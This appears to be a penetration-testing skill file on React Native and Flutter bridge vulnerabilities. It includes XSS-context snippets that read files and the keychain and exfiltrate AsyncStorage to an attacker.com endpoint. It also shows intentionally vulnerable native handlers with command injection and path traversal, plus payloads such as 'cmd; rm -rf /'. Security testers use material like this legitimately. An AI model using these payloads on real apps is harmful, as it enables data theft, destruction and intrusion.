---
name: cross-platform-bridge-security
aliases: ["cross-platform-bridge-security"]
category: vulnerabilities
description: React Native and Flutter bridge security — JS-to-native message injection, platform channel exploitation, method channel argument manipulation, and CodePush/OTA update hijacking
depends_on: [mobile-deep-link-hijacking]
---

# React Native & Flutter Bridge Security

React Native and Flutter apps communicate between JavaScript/Dart and native code through bridge/channel mechanisms. Every bridge method is an RPC call from the web layer to native OS APIs. A vulnerability in the bridge is a path from XSS to native code execution.

## React Native Bridge Architecture

```
┌──────────────────────────────┐
│ JavaScript (JS Bundle)       │
│ - Business logic             │
│ - UI rendering               │
│ - Calls NativeModules.xxx()  │
├──────────────────────────────┤
│ Bridge (serialized JSON)     │ ← EVERY call is serialized JSON over async bridge
├──────────────────────────────┤
│ Native Modules (Java/Kotlin/ │
│   ObjC/Swift)               │
│ - Camera, Location, Storage  │
│ - File system, Keychain, SQL │
│ - Custom native code         │
└──────────────────────────────┘
```

## Flutter Bridge Architecture

```
┌──────────────────────────────┐
│ Dart (Flutter Framework)     │
│ - UI and business logic      │
│ - Calls MethodChannel.invoke │
├──────────────────────────────┤
│ Platform Channels            │
│ (binary serialized messages) │
├──────────────────────────────┤
│ Android/iOS Host             │
│ - Platform-specific APIs     │
│ - Native plugins             │
└──────────────────────────────┘
```

## React Native Vulnerabilities

### 1. Native Module Method Injection

React Native exposes native modules to JavaScript. If XSS is found in the JS bundle:

```javascript
// From XSS in the JS context:
import { NativeModules } from 'react-native';

// Access native modules directly
const { FileSystem, Keychain, Calendar } = NativeModules;

// Read arbitrary files via native file system module
FileSystem.readFile('/etc/passwd', 'utf8').then(console.log);

// Read keychain/keystore
Keychain.getGenericPassword().then(console.log);

// Send SMS via native SMS module
NativeModules.SmsModule.send('attacker-number', 'stolen data');
```

**Enumerating available native modules from XSS**:
```javascript
// List all native modules
console.log(Object.keys(NativeModules));

// Access each one and enumerate its methods
Object.keys(NativeModules).forEach(name => {
    const mod = NativeModules[name];
    console.log(name, Object.keys(mod));
});
```

### 2. Bridge Parameter Injection

Native module methods receive JSON-serialized parameters. Native code often trusts these:

```java
// Android native module — VULNERABLE
@ReactMethod
public void openFile(String filePath, Promise promise) {
    // filePath comes from JavaScript, goes directly to file system
    File file = new File(filePath);  // Path traversal!
}

@ReactMethod
public void executeCommand(String command, Promise promise) {
    Runtime.getRuntime().exec(command);  // Command injection!
}

@ReactMethod
public void loadWebView(String url) {
    webView.loadUrl(url);  // javascript: URL → XSS in WebView
}
```

**Testing**: For every `@ReactMethod`, test what happens with:
- Directory traversal: `../../../etc/passwd`
- Command injection: `cmd; rm -rf /`
- URL scheme injection: `javascript:alert(1)`, `file:///etc/passwd`
- SQL injection (if method hits database)

### 3. CodePush / OTA Update Hijacking

React Native apps can update JavaScript bundles over-the-air without app store review:

```javascript
import CodePush from 'react-native-code-push';

// VULNERABLE: HTTP deployment or no signature verification
CodePush.sync({
    deploymentKey: 'production-key',
    updateDialog: false  // No user prompt
});
```

**Attack**: MITM the CodePush download → serve malicious JS bundle → full app compromise without user interaction.

**Detection**:
```bash
# Decompile app, find CodePush configuration
grep -r "CodePush\|codePush\|CodePushDeploymentKey" extracted/
# Check if deployment URL is HTTP (not HTTPS)
grep -r "http://.*codepush" extracted/
```

### 4. Hermes / JSC Engine Exploitation

React Native uses JavaScriptCore (iOS) or Hermes (Android/iOS) as the JS engine:

- JSC has had memory corruption vulnerabilities — if the app uses an outdated version
- Hermes bytecode: if the app loads precompiled Hermes bytecode and the format is exploitable

### 5. AsyncStorage Data Exposure

React Native's AsyncStorage is unencrypted on both platforms:

```javascript
// From XSS: dump all AsyncStorage
import AsyncStorage from '@react-native-async-storage/async-storage';
AsyncStorage.getAllKeys().then(keys => {
    AsyncStorage.multiGet(keys).then(data => {
        // Exfiltrate all stored data
        fetch('https://attacker.com/exfil', {
            method: 'POST', body: JSON.stringify(data)
        });
    });
});
```

## Flutter Vulnerabilities

### 1. Platform Channel Abuse

Flutter uses MethodChannel for native communication:

```dart
// Dart side
const channel = MethodChannel('com.app/files');
final result = await channel.invokeMethod('readFile', {'path': filePath});
```

```kotlin
// Android native side — VULNERABLE
MethodChannel(flutterEngine.dartExecutor, "com.app/files").setMethodCallHandler { call, result ->
    when (call.method) {
        "readFile" -> {
            val path = call.argument<String>("path")  // No validation
            val content = File(path).readText()       // Path traversal!
            result.success(content)
        }
        "executeCommand" -> {
            val cmd = call.argument<String>("command")
            Runtime.getRuntime().exec(cmd)            // Command injection!
            result.success(null)
        }
    }
}
```

**Testing**: For every MethodChannel handler, test:
- Path traversal in file arguments
- Command injection in shell arguments
- URL injection in WebView load arguments
- SQL injection in query arguments
- Type confusion (Map where String expected, List where Map expected)

### 2. Platform Channel Discovery

**From decompiled APK (Android)**:
```bash
# Find MethodChannel registrations
grep -r "MethodChannel(" --include="*.smali" extracted/
grep -r "setMethodCallHandler" --include="*.smali" extracted/

# Find channel names
grep -roh 'const-string.*"com\.[^"]*"' extracted/smali/ | sort -u
```

**From decompiled iOS app**:
```bash
# Find FlutterMethodChannel
grep -r "FlutterMethodChannel" extracted/
grep -r "setMethodCallHandler" extracted/
```

### 3. Dart FFI Exploitation

Flutter can call native C libraries via FFI:

```dart
import 'dart:ffi';
final lib = DynamicLibrary.open('libcustom.so');
final func = lib.lookup<NativeFunction<Void Function(Pointer<Utf8>)>>('process');
```

If Dart code passes user-controlled data to FFI functions → buffer overflow, format string, or command injection.

### 4. Flutter WebView Plugin Abuse

```dart
// webview_flutter plugin
WebView(
    javascriptMode: JavascriptMode.unrestricted,
    onWebViewCreated: (controller) {
        controller.loadUrl(userProvidedUrl);  // VULNERABLE
    }
)
```

If `userProvidedUrl` comes from a deep link or push notification payload:
- `javascript:alert(1)` → JS execution in WebView
- `file:///data/data/com.app/...` → local file read
- Custom scheme registered by the app

## Testing Methodology

### React Native

1. **Extract JS bundle**: `assets/index.android.bundle` or `main.jsbundle` (iOS)
2. **Format the bundle**: Use `react-native-decompiler` or `js-beautify`
3. **Find NativeModules calls**: Search for `NativeModules.` in formatted bundle
4. **Map exposed native methods**: Trace each `NativeModules.{Module}.{method}` call
5. **Find CodePush/OTA config**: Search for deployment keys and update URLs
6. **Test each native method**: If XSS is found (or if the app accepts user input that reaches JS), test parameter injection

### Flutter

1. **Extract**: `libapp.so` (Android) / `App.framework` (iOS)
2. **Analyze**: Use `blutter` or `reFlutter` to extract Dart code
3. **Find MethodChannel definitions**: Search for `MethodChannel(` in Dart code
4. **Map channel names to native handlers**: Match Dart MethodChannel names to native side registrations
5. **Test each handler**: Parameter injection, type confusion, boundary testing

### Common to Both

- [ ] Decompile and extract all JavaScript/Dart code
- [ ] Map all bridge communications (JS→Native, Dart→Native)
- [ ] Test each bridge method for parameter injection
- [ ] Check for OTA update mechanisms and their security
- [ ] Check AsyncStorage/SharedPreferences for sensitive unencrypted data
- [ ] Test deep link → bridge method → native API chains

## Validation

- **Native module access confirmed**: From JS context, called native module method
- **Parameter injection successful**: Malicious parameter caused unintended native behavior
- **Path traversal executed**: File read from outside app sandbox
- **OTA update intercepted**: CodePush/OTA served malicious update
- **Channel handler exploited**: Platform channel method called with attacker arguments

## Impact

- Local file system access beyond app sandbox
- Keychain/Keystore credential exfiltration
- Native code execution via command injection
- JS bundle replacement → persistent app compromise
- Cross-app data access via exposed native APIs
- Privacy violation (camera, mic, location, contacts)

## Pro Tips

1. React Native's `NativeModules` object is the keys to the kingdom — enumerate it first from any JS execution context
2. Flutter's Debug builds include the Dart VM service on a local port — check for debugging left enabled
3. CodePush with mandatory updates and no signature check = remote code execution for every user
4. The JS bundle often contains hardcoded API keys, tokens, and secrets — read it carefully
5. Both frameworks use serialization (JSON/binary) for bridge communication — test for deserialization vulnerabilities in the native handler
6. React Native's `Linking` API handles deep links — test every deep link path for bridge method invocation
7. Android `@ReactMethod` annotations execute on a background thread by default — race conditions in stateful native modules
8. Flutter's `MethodChannel` returns are asynchronous — stale data between sequential channel calls is a TOCTOU opportunity
